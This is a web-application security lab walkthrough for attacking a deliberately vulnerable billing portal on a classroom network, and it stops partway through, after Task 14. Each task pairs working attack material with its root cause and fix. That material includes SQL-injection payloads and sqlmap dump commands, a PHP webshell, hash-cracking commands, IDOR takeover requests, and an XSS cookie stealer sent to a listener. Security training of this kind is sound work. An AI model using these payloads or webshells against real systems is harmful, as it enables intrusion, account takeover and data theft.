# eLECTRA - Web Application Exploitation & Discovery

Exploiting the eLECTRA online electricity billing portal across the full web-application kill chain: recon and information disclosure, reflected/stored XSS, SQL injection (auth bypass, verbose extraction, blind, write-query), IDOR, unrestricted file upload and filter bypass, hash cracking, `.htaccess` handler hijacking, OS command injection, and CSRF - with every finding documented from an attacker's perspective, mapped to OWASP/CWE/MITRE ATT&CK, and paired with its root cause and fix.

## Lab Environment

| Item                          | Value                                                                        |
|-------------------------------|------------------------------------------------------------------------------|
| Target                        | eLECTRA billing portal `http://192.168.77.80/` (isolated classroom LAN)      |
| Scope                         | **`192.168.77.80` ONLY** - no scanning or attacking anything else            |
| Stack fingerprint             | Laravel / PHP + MySQL + Apache *(confirm from `Server` / `X-Powered-By` headers, `laravel_session` cookie, Whoops/Ignition error pages)* |
| Starter account (customer)    | `m.holloway@electra.lab` / `password123`                                     |
| Staff accounts (discovered)   | `a.deshmukh@electra.lab` / `admin123`, `v.malone@electra.lab` / `trustno1` *(from `install-notes.txt`)* |
| DB credentials (discovered)   | `electra` / `electraapp` / `electra123` *(from `install-notes.txt`)*         |
| Attacker box                  | Kali (Firefox, Burp Suite Community, john/hashcat, sqlmap, `nc`, `python3 -m http.server`) |
| Web-server user (post-RCE)    | `www-data` (uid=33) *(confirm against your own `id` output)*                 |

### Setup

Burp Suite is the workhorse: the browser proxies every request through Burp (`127.0.0.1:8080`) so requests can be inspected, tampered, and replayed before they leave the machine.

```
# Firefox → Settings → Network → Manual proxy: HTTP Proxy 127.0.0.1 : 8080 (also use for HTTPS)
# Burp → Temporary project → Use Burp defaults
# Proxy → Intercept: load http://192.168.77.80/ to confirm the request appears in Burp
```

<img width="594" height="353" alt="image" src="https://github.com/user-attachments/assets/23a7f84c-865e-4ecc-bee7-a3f21724a27f" />

**Prerequisites completed**

- Burp proxy configured and CA certificate trusted; verified Intercept freezes a request to the lab URL and Repeater round-trips it
- `john`/`hashcat` present with `rockyou.txt` at `/usr/share/wordlists/rockyou.txt`
- `sqlmap` present
- Read the five words every section assumes: **URL, parameter, method, cookie, status code**

**Two habits that save hours**

- **Test the raw response, not the rendered page.** Use `Ctrl+U` (view-source) or the Burp response pane and search for your input there.
- **Quotes are context-sensitive.** On this lab the same parameter lands in a SQL string *and* an HTML sink, so a payload with a single quote (`alert('x')`) breaks the SQL string first and throws a DB error; quote-free payloads (`<img src=x onerror=alert(1)>`) pass through.

**Grading:** three tasks are required for everyone - **Task 5 (SQLi Auth Bypass), Task 10 (sqlmap Automation), Task 13 (Upload Filter Bypass)** - plus any three more attack tasks from Tasks 3-18. Six graded tasks, 100 points. Tasks 1-2 are ungraded prerequisites; Task 19 is optional extra credit.

* * *

## Task Summary Table

| #  | Task                          | Vulnerability class              | Where / endpoint                  | Key payload / action                         | Tools            | OWASP (2021) | CWE     |
|----|-------------------------------|----------------------------------|-----------------------------------|----------------------------------------------|------------------|--------------|---------|
| 1  | Lab Access & Burp Setup       | *(prerequisite)*                 | browser                           | configure Burp proxy + intercept             | Burp             | -            | -       |
| 2  | Map the Application           | *(prerequisite)*                 | all roles                         | build endpoint/role map from Burp history    | Burp             | -            | -       |
| 3  | Recon: Information Disclosure | Sensitive data exposure          | `/robots.txt`, `/install-notes.txt`, `/uploads/` | read leftover files + dir listing  | browser          | A05 / A01    | CWE-538 / CWE-548 |
| 4  | Reflected XSS                 | Reflected XSS                    | `/lookup?connection=`             | `<img src=x onerror=alert(document.domain)>` | browser          | A03          | CWE-79  |
| 5  | **SQLi Auth Bypass** (req)    | SQL injection (auth)             | `/login`, `/admin/login`          | `' OR '1'='1'#`                              | browser/Burp     | A03          | CWE-89  |
| 6  | IDOR: Account Manipulation    | Broken object-level authz        | `/home/profile/update?id=`        | change hidden `id` to another customer       | Burp Repeater    | A01          | CWE-639 |
| 7  | File Upload → RCE             | Unrestricted upload / RCE        | `/home/upload` (`file`)           | spoof file-part `Content-Type: image/png`    | Burp             | A03 / A04    | CWE-434 |
| 8  | Verbose SQLi Extraction       | SQL injection (UNION/error)      | `/lookup?connection=`             | `ORDER BY` count → `UNION SELECT` dump        | Burp Repeater    | A03          | CWE-89  |
| 9  | Blind SQL Injection           | Blind SQLi (boolean/time)        | `/quick/check?connection=`        | `' AND 1=1-- -` vs `1=2`; `SLEEP(3)`          | Burp Repeater    | A03          | CWE-89  |
| 10 | **sqlmap Automation** (req)   | SQL injection (automated)        | `/lookup`, `/quick/check`, `/login` | `sqlmap --batch --dump`                     | sqlmap           | A03          | CWE-89  |
| 11 | Cracking the Hashes           | Weak password storage            | terminal                          | `hashcat -m 0` / `john --format=raw-md5`      | john/hashcat     | A02          | CWE-916 |
| 12 | Stored XSS: Session Hijacking | Stored XSS → session theft       | `/home/profile` → `/admin/customers` | cookie-stealer in `name`; replay cookie    | browser/listener | A03 / A07    | CWE-79 / CWE-1004 |
| 13 | **Upload Filter Bypass** (req)| Blacklist upload bypass          | `/home/upload/avatar` (`avatar`)  | `shell.phtml`                                 | browser          | A05          | CWE-434 |
| 14 | The Full Attack Chain         | Chaining                         | multiple                          | recon → blind SQLi → crack → staff → impact   | all              | -            | -       |
| 15 | SQLi in Write Queries         | SQL injection (UPDATE)           | `/home/profile/update`            | `... WHERE 1=1-- -` mass password reset       | Burp Repeater    | A03          | CWE-89  |
| 16 | `.htaccess` Hijacking         | Config upload → RCE              | `/home/upload/avatar`             | `AddHandler ... .txt` + PHP `note.txt`        | browser          | A05          | CWE-434 |
| 17 | OS Command Injection          | OS command injection             | `/admin/tools/ping?host=`         | `127.0.0.1;id`                                | browser/`nc`     | A03          | CWE-78  |
| 18 | CSRF                          | Cross-site request forgery       | `/home/profile/update`            | `<img src=...update?id=3&...>`                | browser          | A01          | CWE-352 |
| 19 | Remediation *(extra credit)*  | Secure coding                    | source                            | patch 3 findings, re-run exploits             | editor           | -            | -       |

> **Required tasks are bold.** Elective tasks count toward the "choose 3" requirement. ATT&CK mapping: web-app exploitation maps to **T1190 (Exploit Public-Facing Application)** across the board, with per-task sub-techniques noted in each entry.

* * *

## Prerequisites (Tasks 1-2)

### Task 1 - Lab Access & Burp Setup

**Where:** browser | **Tools:** Burp Suite (Community), dev tools | **Graded:** No (prerequisite)

**Do:** Read the rules of engagement, note the lab URL (`http://192.168.77.80/`) and starter account (`m.holloway@electra.lab` / `password123`), then complete the Burp proxy setup. Confirm a request to the lab URL appears frozen in **Proxy → Intercept**.

<img width="617" height="392" alt="image" src="https://github.com/user-attachments/assets/2536c171-1aca-4037-9e4a-0b2efb6b9799" />

**What this reveals to an attacker:** Nothing is attacked yet - this establishes the tap. Once the browser proxies through Burp, every request and response is visible and editable before it leaves the machine, which is the precondition for every tampering step that follows. The key realisation is that the browser is only a convenient UI; the real attack surface is the HTTP request, and Burp is where that request is controlled.

**Submit:** A screenshot of Burp intercepting a request to the lab URL plus a Repeater round-trip.

### Task 2 - Map the Application

**Where:** browser | **Tools:** Burp Proxy history | **Graded:** No (prerequisite)

**Do:** Click through every feature in every role you have (anonymous, customer, and staff once bypassed) and build the endpoint map *yourself* before comparing. Note every form, parameter, cookie, leftover file, and the role matrix. The navigation bar is itself a map: anonymous sees Bill Lookup / Quick Check / Login / Register / Staff; customers also see My Dashboard / My Account / Upload Documents; staff see Admin Dashboard / Customers / Diagnostics.

**Endpoint map (discover first, then compare):**

| Endpoint                        | Method   | Who      | UI location            | Interesting input                       |
|---------------------------------|----------|----------|------------------------|-----------------------------------------|
| `/lookup`                       | GET      | anyone   | Bill Lookup            | `connection`                            |
| `/quick/check`                  | GET      | anyone   | Quick Check            | `connection`                            |
| `/login`, `/register`           | POST     | anyone   | Login / Register       | `email`, `password`, `customerId`, ...  |
| `/admin/login`                  | POST     | anyone   | Staff (top right)      | `email`, `password`                     |
| `/home`, `/home/pay`, `/home/quick` | GET  | customer | My Dashboard           | none                                    |
| `/home/profile`, `/home/profile/update` | GET | customer | My Account         | `id`, `name`, `email`, `address`, `password` |
| `/home/upload`, `/home/upload/avatar` | POST | customer | Upload Documents    | file uploads (`file`, `avatar`)         |
| `/home/pdf`                     | POST     | customer | My Dashboard           | `month`, `year`                         |
| `/admin`, `/admin/store`, `/admin/updaterate` | GET/POST | staff | Admin Dashboard | bill fields, `rate`                     |
| `/admin/customers`              | GET      | staff    | Customers              | `q`                                     |
| `/admin/tools`, `/admin/tools/ping` | GET  | staff    | Diagnostics            | `host`                                  |

![image](PASTE-SCREENSHOT-endpoint-map-notes.png)

**What this reveals to an attacker:** The map *is* the attack plan. Role boundaries (`/home/*` customer, `/admin/*` staff) mark exactly where authorization bugs live; parameters that flow into queries (`connection`, `id`, `q`, `host`) mark where injection lives; the two upload forms mark where RCE lives. Fingerprinting the stack (the `laravel_session` cookie = Laravel, Whoops/Ignition error pages = PHP framework in debug mode) tells the attacker which weaknesses are plausible before a single payload is sent. Writes carried over GET (profile update) stand out immediately as IDOR + CSRF candidates.

**Submit:** Your completed endpoint map plus notes on two information leaks you discovered.

* * *

## Beginner Tasks (3-7)

### Task 3 - Recon: Information Disclosure

**Where:** browser | **Graded:** Elective (choose 3) | **OWASP:** A05 Security Misconfiguration / A01 | **CWE:** CWE-538 (Files Accessible to External Parties) / CWE-548 (Directory Listing) | **ATT&CK:** T1190, T1083

**Do:** Fetch these four URLs in the address bar, then follow every path `robots.txt` disallows.

```
http://192.168.77.80/robots.txt
http://192.168.77.80/install-notes.txt
http://192.168.77.80/uploads/
http://192.168.77.80/nonexistent-page
```

**What you find:**
- `robots.txt` disallows `/uploads/`, `/backup/`, and `/install-notes.txt` - a treasure map of what the site does not want crawled.
- `install-notes.txt` is a deployment note left in the web root containing **staff logins** (`a.deshmukh@electra.lab`/`admin123`, `v.malone@electra.lab`/`trustno1`), **database credentials** (`electra`/`electraapp`/`electra123`), and `<-- CHANGE THIS` comments.
- `/uploads/` renders an Apache "Index of /uploads" page - directory listing is enabled, so anyone can browse customer documents unauthenticated.

![image](PASTE-SCREENSHOT-install-notes-contents.png)
![image](PASTE-SCREENSHOT-robots-and-uploads-listing.png)

**What this reveals to an attacker:** A `Disallow` list hands the attacker the exact paths to try first. The deployment note is initial access handed over for free - staff credentials skip the entire auth-bypass step, and the DB credentials confirm the backend for later injection work. Directory indexing on `/uploads/` means any file landed there (including a webshell from Task 7/13) is reachable and browsable without authentication. Leftover deployment files are a staple of real incident response.

**Root cause:** Sensitive files inside the document root; directory indexing left on; credentials stored in a web-reachable file.
**Fix:** Move the file outside the web root, disable `Options Indexes`, return generic 404/403 pages, keep credentials out of any web-reachable file.

**Submit:** Full contents of `install-notes.txt` and the `robots.txt` disallow list (screenshot each).

### Task 4 - Reflected XSS on the Statement Lookup

**Where:** browser | **Graded:** Elective (choose 3) | **OWASP:** A03 Injection | **CWE:** CWE-79 (Cross-site Scripting) | **ATT&CK:** T1190, T1059.007

**Do:** Canary `/lookup` first in view-source (not the rendered page), confirm the reflection is unescaped, then fire a **quote-free** payload (this parameter also lands in a SQL query, so single quotes break the SQL string before the XSS runs).

```
# Step 1 - canary, then Ctrl+U and search for it
xssTEST123
<b>canary</b>

# Step 2 - quote-free payloads
http://192.168.77.80/lookup?connection=<img src=x onerror=alert(document.domain)>
http://192.168.77.80/lookup?connection=<script>alert(1)</script>
```

![image](PASTE-SCREENSHOT-xss-alert-box.png)
![image](PASTE-SCREENSHOT-viewsource-unescaped-input.png)

**What this reveals to an attacker:** The lookup page prints "Showing statement history for connection ID: `<your input>`" straight into the HTML with no escaping (Blade `{!! $q !!}` instead of `{{ $q }}`). The browser cannot tell the attacker's markup from the page's own, so injected JavaScript executes in the victim's browser session - the groundwork for session theft, credential harvesting, or drive-by requests. The **error message is a second sink**: a single-quote payload reflects into a "Database error:" box, so even the error page is XSS-able (and a preview of the SQLi in Task 5/8).

**Root cause:** Unescaped output of a user-controlled parameter.
**Fix:** Contextual output encoding (let the template escape by default), a Content-Security-Policy header, and input validation (a connection ID is 10 digits - enforce it).

**Submit:** A screenshot of the alert box and of view-source showing your input unescaped.

### Task 5 - SQL Injection: Authentication Bypass  *(REQUIRED)*

**Where:** browser | **Graded:** **Required** | **OWASP:** A03 Injection | **CWE:** CWE-89 (SQL Injection) | **ATT&CK:** T1190

**Do:** Bypass the customer login (`/login`) and the staff login (`/admin/login`), then work through the variation table until you can explain each one. **Stay logged in** - later exercises build on this session.

**Probe** (compare a `'` against a normal failed login - a DB error / 500 / different message is the smoking gun; this lab even prints the SQL it was building):
```
Email: test'-- -
Password: anything
```

**Exploit** (type into the Email field - not a URL trick):
```
E-Mail Address: ' OR '1'='1'#
Password: anything
```
The server executes `SELECT * FROM users WHERE email = '' OR '1'='1' #' AND password = MD5('...')` - `#` comments out the password check, `'1'='1'` is always true, so the first customer row is returned and you are logged in as **Marcus Holloway** with no password. Repeat identically on `/admin/login` to land in the staff **Billing Console** as **Anita Deshmukh**.

| Payload (email field)                 | Effect                                        |
|---------------------------------------|-----------------------------------------------|
| `' OR '1'='1'#`                       | logs in as the first user (id 1)              |
| `' OR email='p.raghavan@electra.lab'#`| logs in as a chosen user                      |
| `' OR 1=1 LIMIT 1-- -`                | same, `-- ` comment style (trailing space)    |
| `' OR '1'='1' LIMIT 3,1-- -`          | pick a different row                          |
| password field: `') OR ('1'='1`      | injection through the password field (wrapped in `MD5('...')`) |

https://drive.google.com/file/d/1dTBcOjNVfnXPfvKQsGLeBH8JsYk01MRY/view?usp=sharing

> **Client-side validation note:** if a form refuses the payload (`type="email"` asking for an `@`), that check runs only in the browser. Defeat it by right-click → Inspect → change `type="email"` to `type="text"`, or edit the request in Burp Repeater - nothing the browser checks can reach the request once it leaves the browser. On the current lab the email field is a plain text box, so the payload submits with no complaint.

**What this reveals to an attacker:** Login credentials themselves are the injection point - the attacker authenticates as any user, customer or staff, without ever knowing a password. Staff access unlocks the admin console (rate changes, bill issuance, the customer directory), so a single always-true condition collapses the entire authorization model.

**Root cause:** User input concatenated into the SQL string; `#`/`-- ` truncate the password comparison and `OR` makes the condition unconditional.
**Fix:** Prepared statements with bound parameters (`User::where('email', $email)->first()` / `DB::select('... WHERE email = ?', [$email])`), server-side validation, uniform login-failure messages.

**Submit:** Screenshots of the customer dashboard as Marcus Holloway and the staff Billing Console after the bypass (no password used).

### Task 6 - IDOR: Account Manipulation

**Where:** browser | **Tools:** Burp Repeater | **Graded:** Elective (choose 3) | **OWASP:** A01 Broken Access Control | **CWE:** CWE-639 (Authorization Bypass Through User-Controlled Key) | **ATT&CK:** T1190

**Do:** Find where the record `id` comes from, change it to another customer's, and take over that account by setting a password. Then verify by logging in as them.

**Probe:** On **My Account**, change your address and submit. The address bar only shows `/home` (the handler 302-redirects), so open dev tools (F12) → Network and click the update row to see the real request:
```
GET /home/profile/update?id=1&name=Marcus+Holloway&email=m.holloway%40electra.lab&address=...&password=
```
Right-click → Inspect shows the source: `<input type="hidden" name="id" value="1">`. The server trusts that `id` blindly.

**Exploit** (paste into the address bar, or edit in Burp Repeater):
```
http://192.168.77.80/home/profile/update?id=3&name=Daniel%20Okafor&email=d.okafor@electra.lab&address=1%20Attacker%20Way&password=pwned123
```
You just edited customer 3's account and set a password - log in with the normal form as `d.okafor@electra.lab` / `pwned123` for full account takeover. (Verify the victim by bypassing to them: `' OR email='d.okafor@electra.lab'#`.)

![image](PASTE-SCREENSHOT-tampered-get-request.png)
![image](PASTE-SCREENSHOT-victim-account-changed.png)

**What this reveals to an attacker:** The record being edited is chosen by a client-supplied hidden field, not by the session, so the attacker rewrites any customer's profile - name, email, and crucially password - turning a profile form into one-request account takeover of the entire customer base. The sequential integer `id` means targets are trivially enumerable. Because the write rides on a **GET with no CSRF token**, it is also drive-by exploitable (Task 18): `<img src="http://192.168.77.80/home/profile/update?id=3&address=...">` on any page the victim visits.

**Root cause:** (a) the record is taken from client input instead of `Auth::user()`; (b) a state change over GET with no CSRF protection.
**Fix:** Derive the record from the authenticated session, use POST/PUT with CSRF tokens for writes, re-authorize every object access server-side.

**Submit:** A screenshot of the tampered GET request (Network tab or Burp) and of the victim's account showing your change.

### Task 7 - Unrestricted File Upload → RCE

**Where:** text editor, browser | **Tools:** Burp Suite | **Graded:** Elective (choose 3) | **OWASP:** A03 / A04 Insecure Design | **CWE:** CWE-434 (Unrestricted Upload of File with Dangerous Type) | **ATT&CK:** T1190, T1505.003 (Web Shell)

**Do:** Create a one-line webshell, get it accepted by spoofing the file part's `Content-Type` in Burp, then execute `?cmd=id` and read the `.env` through it. Repeat without Burp to watch the browser fail.

**Probe** (the "Upload supporting document" form, field `file`, claims JPG/PNG only): a `.jpg` works and the banner names the path `/uploads/<name>.jpg`; a real PNG renamed `shell.php` is still rejected, so the check is on the **declared Content-Type**, which the browser always sets truthfully.

**Webshell** (`nano shell.php`):
```php
<?php echo shell_exec($_GET["cmd"]); ?>
```

**Exploit:** With Burp Intercept on, upload `shell.php`. In the frozen request, find the `file` part and change its header:
```
Content-Disposition: form-data; name="file"; filename="shell.php"
Content-Type: image/png          # was application/x-php or application/octet-stream
```
Forward it → banner reads `Document uploaded successfully: /uploads/shell.php`. Run it:
```
http://192.168.77.80/uploads/shell.php?cmd=id
http://192.168.77.80/uploads/shell.php?cmd=cat%20/var/www/electra/.env
http://192.168.77.80/uploads/shell.php?cmd=ls%20-la%20/var/www/electra
```
`id` returns `uid=33(www-data) gid=33(www-data)` - the server executed your PHP.

![image](PASTE-SCREENSHOT-burp-content-type-edit.png)
![image](PASTE-SCREENSHOT-webshell-id-output.png)
![image](PASTE-SCREENSHOT-webshell-env-read.png)

**What this reveals to an attacker:** This is **remote code execution** - the highest-impact web finding there is. The attacker runs arbitrary OS commands as `www-data`, and reading `.env` hands over the application's database password and `APP_KEY` (the jackpot for decrypting sessions and pivoting to the database directly). Because the filename/extension is preserved and the file lands in the executable web root, any single tampered upload becomes a persistent shell. The uncensored browser upload failing every time is the lesson: only a request-tampering tool can lie about `Content-Type`.

**Root cause:** The check trusts the client-supplied `Content-Type`, keeps the original filename/extension, and stores the file inside the web root where `.php` executes.
**Fix:** Never store uploads in the executable web root; generate server-side names; allow-list extensions and verify real content (re-encode images); serve downloads from a non-executing domain; disable script execution in the upload directory.

**Submit:** The Burp Content-Type edit, the webshell `id` output, and the `.env` read.

* * *

## Intermediate Tasks (8-13)

### Task 8 - Verbose SQL Injection: Manual Extraction

**Where:** browser | **Tools:** Burp Repeater | **Graded:** Elective (choose 3) | **OWASP:** A03 Injection | **CWE:** CWE-89 | **ATT&CK:** T1190

**Do:** Count the columns on `/lookup?connection=`, place a `UNION SELECT`, then extract the `users` and `admins` tables by hand. Try the error-based variant too.

```
# column count - increase n until it errors
http://192.168.77.80/lookup?connection=4100237811' ORDER BY 1-- -
http://192.168.77.80/lookup?connection=4100237811' ORDER BY 8-- -

# find which columns print, then dump
' UNION SELECT 1,2,3,4,5,6,7-- -
' UNION SELECT 1,name,email,password,5,6,7 FROM users-- -
' UNION SELECT 1,name,email,password,5,6,7 FROM admins-- -

# error-based single value
' AND EXTRACTVALUE(1,CONCAT(0x7e,VERSION()))-- -
```

![image](PASTE-SCREENSHOT-column-count-probe.png)
![image](PASTE-SCREENSHOT-union-column-placement.png)
![image](PASTE-SCREENSHOT-dumped-users-and-admins.png)

**What this reveals to an attacker:** `UNION SELECT` appends attacker-chosen rows to the page's own results, so the search box prints the contents of any table - here, every customer and staff **name, email, and MD5 password hash**. Those hashes feed directly into the cracking step (Task 11) and the full chain (Task 14). `information_schema` would let the attacker enumerate the whole schema first on an unfamiliar app; on this one the table/column names are already known from the map.

**Root cause / Fix:** Same as Task 5 - string-concatenated SQL. Parameterised statements make the payload inert data.

**Submit:** Screenshots of the column-count probe, the UNION placement, and the dumped rows (name, email, hash) for both `users` and `admins`.

### Task 9 - Blind SQL Injection

**Where:** browser | **Tools:** Burp Repeater | **Graded:** Elective (choose 3) | **OWASP:** A03 Injection | **CWE:** CWE-89 | **ATT&CK:** T1190

**Do:** Prove the boolean oracle on `/quick/check` (it only answers FOUND / NOT FOUND), extract at least four characters of an admin hash by hand, then land a time-based `SLEEP` and measure it in Repeater.

```
# boolean oracle - same length, same HTTP 200, only the verdict differs
/quick/check?connection=4100237811' AND 1=1-- -   → FOUND
/quick/check?connection=4100237811' AND 1=2-- -   → NOT FOUND

# one character at a time
' AND (SELECT SUBSTRING(password,1,1) FROM admins WHERE id=1)='d'-- -

# time-based (watch Repeater's response-time display)
/quick/check?connection=4100237811' AND IF(1=1,SLEEP(3),0)-- -   (waits ~3s)
/quick/check?connection=4100237811' AND IF(1=2,SLEEP(3),0)-- -   (instant)
```

![image](PASTE-SCREENSHOT-found-vs-notfound-pair.png)
![image](PASTE-SCREENSHOT-repeater-sleep-timing.png)

**What this reveals to an attacker:** Even a page that shows no data leaks everything one bit at a time. A TRUE/FALSE (or fast/slow) difference is a complete oracle: the condition still runs inside the database, so the attacker reconstructs password hashes, schema, and any other value character by character. This is why "we don't display the query result" is not a defence. **Caution:** `SLEEP()` runs once per evaluated row, so keep the condition targeted to one row (`4100237811' AND ...`) to measure a single sleep.

**Root cause / Fix:** The page filters the output but still runs the condition in the database. Parameterisation is the only real fix; WAFs and allow-lists are speed bumps.

**Submit:** Screenshots of the FOUND vs NOT FOUND pair, your partial hash-extraction notes, and Repeater's response time for the SLEEP payload.

### Task 10 - sqlmap: Automating Discovery  *(REQUIRED)*

**Where:** terminal | **Graded:** **Required** | **OWASP:** A03 Injection | **CWE:** CWE-89 | **ATT&CK:** T1190

**Do:** Run the detect → enumerate → dump workflow against `/lookup`, then a boolean-technique extraction against `/quick/check`. Read the injection-point block critically.

```bash
# detect & fingerprint
sqlmap -u "http://192.168.77.80/lookup?connection=4100237811" --batch --dbms=mysql
# enumerate
sqlmap -u "http://192.168.77.80/lookup?connection=4100237811" --batch --dbs
sqlmap -u "http://192.168.77.80/lookup?connection=4100237811" --batch -D electra --tables
sqlmap -u "http://192.168.77.80/lookup?connection=4100237811" --batch -D electra -T users --columns
# dump what matters
sqlmap -u "http://192.168.77.80/lookup?connection=4100237811" --batch -D electra -T users -C name,email,password --dump
sqlmap -u "http://192.168.77.80/lookup?connection=4100237811" --batch -D electra -T admins --dump
# blind endpoint - boolean then time
sqlmap -u "http://192.168.77.80/quick/check?connection=4100237811" --batch --technique=B --dbms=mysql -D electra -T admins --dump
# POST body (login is injectable too)
sqlmap -u "http://192.168.77.80/login" --data="email=test@test.com&password=test" -p email --batch --technique=E --dbms=mysql --current-db
```
sqlmap recognises MD5 and cracks what it can with its built-in dictionary (`password (password123)`); save the leftovers for Task 11. Add `--cookie="laravel_session=..."` for authenticated pages, `--flush-session` when results are cached, `--no-cast`/`--hex` for retrieval issues.

<img width="611" height="306" alt="image" src="https://github.com/user-attachments/assets/25414b72-76a5-449c-92b1-fc456b82f2ae" />

```
sqlmap -u "http://192.168.77.80/lookup?connection=4100237811" --batch -D electra -T users -C name,email,password --dump
```

<img width="565" height="250" alt="image" src="https://github.com/user-attachments/assets/8cdb8974-ebaa-406d-9451-2d9d0628546d" />


**What this reveals to an attacker:** sqlmap turns the manual proofs from Tasks 8-9 into hundreds of reliable automated requests - detecting the technique, enumerating databases/tables/columns, and dumping (and opportunistically cracking) credentials in minutes. It is the industry-standard tool, and reading its injection-point block (parameter, type, title) is what separates understanding from "it just ran". The same commands transfer unchanged to the graded follow-up application.

**Root cause / Fix:** Same concatenated-SQL flaw; parameterised statements make every one of these techniques inert.

**Submit:** A terminal capture of sqlmap's injection-point block and one completed `--dump`.

### Task 11 - Cracking the Stolen Hashes

**Where:** terminal | **Graded:** Elective (choose 3) | **OWASP:** A02 Cryptographic Failures | **CWE:** CWE-916 (Use of Password Hash With Insufficient Computational Effort) | **ATT&CK:** T1110.002 (Password Cracking)

**Do:** Save the dumped hashes (32 hex chars = unsalted MD5) and crack them against `rockyou.txt`; try rules/mutations on the ones that resist.

```bash
# john
echo '482c811da5d5b4bc6d497ffa98491e38' > hashes.txt
john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
john --show --format=raw-md5 hashes.txt

# hashcat
hashcat -m 0 -a 0 hashes.txt /usr/share/wordlists/rockyou.txt
hashcat -m 0 hashes.txt --show

# escalate on the stubborn ones
hashcat -m 0 -a 0 hashes.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule
```
Most fall immediately; the staff account and at least one customer resist a quick dictionary pass. Getting `a.deshmukh@electra.lab`'s password is the key to the advanced chain (Task 14).

![image](PASTE-SCREENSHOT-cracked-hashes.png)
![image](PASTE-SCREENSHOT-resistant-hashes-note.png)

**What this reveals to an attacker:** Unsalted MD5 is seconds-to-minutes of work on a laptop (billions of guesses per second), so a dumped hash is effectively a plaintext password. Every customer who reused a personal password is now exposed across other sites, and the cracked staff password gives durable, legitimate-looking admin access that survives a webshell being cleaned up.

**Root cause:** Fast, unsalted MD5.
**Fix:** Slow, salted hashing (bcrypt/argon2id), password policy, breach-corpus checks, MFA for staff.

**Submit:** Terminal output showing the cracked hashes and a note of which accounts resist a quick dictionary attack.

### Task 12 - Stored XSS: Session Hijacking

**Where:** browser, listener on Kali | **Graded:** Elective (choose 3) | **OWASP:** A03 Injection / A07 | **CWE:** CWE-79 / CWE-1004 (Sensitive Cookie Without HttpOnly) | **ATT&CK:** T1190, T1539 (Steal Web Session Cookie)

**Do:** Cross perspectives - plant a payload as your **name**, view it through a **staff** session, catch the cookie on your listener, and replay it to become staff.

**Probe** (set Full Name on My Account, then view as staff on `/admin/customers`):
```html
<b>CANARY-STORED</b>
```
If it renders bold in the staff Customers table, the field is unescaped in the staff context.

**Exploit** (confirm `laravel_session` has no HttpOnly tick in dev tools → Application → Cookies; no single quotes so it survives the SQL string on the way in):
```html
<script>new Image().src="http://192.168.77.80:8888/c="+document.cookie</script>
```
Catch it on Kali, then replace your own `laravel_session` with the stolen value and open `/admin`:
```bash
python3 -m http.server 8888      # logs ?c=... ; or: nc -lvnp 8888
```

![image](PASTE-SCREENSHOT-canary-in-staff-customers.png)
![image](PASTE-SCREENSHOT-stolen-cookie-in-listener.png)
![image](PASTE-SCREENSHOT-admin-dashboard-after-replay.png)

**What this reveals to an attacker:** Stored XSS is worse than reflected - the payload lives in the database and detonates in whoever views it, here a **privileged staff user**, with no link to click. Because the session cookie lacks `HttpOnly`, JavaScript reads it and ships it to the attacker, who replays it for a full staff takeover. One stored field becomes a one-shot privilege escalation that fires every time an admin opens the customer directory.

**Root cause:** Unescaped storage + unescaped rendering + a JS-readable session cookie.
**Fix:** Escape output everywhere (`{{ }}` not `{!! !!}`); set `HttpOnly`, `Secure`, `SameSite` on session cookies; add CSP; re-authenticate for sensitive actions.

**Submit:** Screenshots of the canary rendering in the staff Customers page, the stolen cookie arriving in your listener, and the admin dashboard after replaying it.

### Task 13 - Upload Filter Bypass  *(REQUIRED)*

**Where:** text editor, browser | **Graded:** **Required** | **OWASP:** A05 Security Misconfiguration | **CWE:** CWE-434 | **ATT&CK:** T1190, T1505.003 (Web Shell)

**Do:** Fingerprint the photo form's blacklist with the extension matrix, then land and run a `.phtml` webshell (also try `.php5` and `.pht`). This second form ("Upload profile photo", field `avatar`) checks the **filename**, not the Content-Type, so no Burp trick is needed.

**Fingerprint** (attach a differently-named file and click Upload Photo each time):

| Try                              | What it tells you                                                        |
|----------------------------------|--------------------------------------------------------------------------|
| `x.php`                          | blocked, message names `.php` → a blacklist exists                       |
| `x.PhP`, `x.php.`, `x.php.jpg`   | matching is case-insensitive and substring-based (looks *inside* the name) |
| `x.phtml`, `x.php5`, `x.pht`, `x.phar` | which "exotic" script extensions the server still executes         |
| `x.jpg`                          | the happy path still works                                               |
| `.htaccess`                      | whether config files upload (→ Task 16)                                  |

**Exploit** (`.phtml` is off the blacklist and Apache executes it):
```php
# nano shell.phtml
<?php echo shell_exec($_GET["cmd"]); ?>
```
Upload as the Photo → banner `Profile photo uploaded successfully: /uploads/shell.phtml`. Run:
```
http://192.168.77.80/uploads/shell.phtml?cmd=id
```

![image](PASTE-SCREENSHOT-php-blocked-message.png)
![image](PASTE-SCREENSHOT-phtml-shell-id-output.png)

**What this reveals to an attacker:** A blacklist that names the blocked extension enumerates itself - the error message tells the attacker exactly what to avoid, and a blacklist is incomplete by definition. `.phtml` (and `.php5`, `.pht`) still execute, so the attacker gets the same `www-data` RCE as Task 7 with no request tampering at all - just a different filename. Contrast the two upload forms: one trusts the declared `Content-Type` (beaten by editing a header in Burp), the other trusts the filename (beaten by renaming), which is why every upload is tested on all three axes.

**Root cause:** The blacklist does not match the server's real executable set, and files still land in an executable directory.
**Fix:** Allow-list only `.jpg`/`.png` **and** verify real content (re-encode images); store uploads on a non-executing path. A longer blacklist is not a fix.

**Submit:** A screenshot of the "File type not allowed: .php" message and of the `.phtml` shell executing `id`.

* * *

## Advanced Tasks (14-19)

### Task 14 - The Full Attack Chain

**Where:** browser, terminal | **Graded:** Elective (choose 3) | **ATT&CK:** T1190 → T1110.002 → T1078 (Valid Accounts)

**Do:** Set a business goal and work backwards. Goal: *"as a malicious actor, demonstrate business impact on the eLECTRA billing platform."*

**One workable path:**
1. **Recon** (Task 3) → credentials and app map.
2. **Blind SQLi** (Task 9/10) with `sqlmap --technique=B` on `/quick/check` → dump `admins` → MD5 of `a.deshmukh@electra.lab`.
3. **Crack** (Task 11) → staff password → log in at `/admin/login` (or replay a stolen session from Task 12).
4. **Damage assessment as staff, all in the browser:**
   - **Admin Dashboard** → the rate form posts to `/admin/updaterate`: change the tariff rate (billing fraud - every future bill is computed from it). The bill form posts to `/admin/store` (fraudulent statements to any customer).
   - **Customers tab** → harvest the PII of all 14 customers (report the *scale*; do **not** exfiltrate the data anywhere).
5. **Document** the chain and its business impact (billing fraud scale = rate × units × customers).

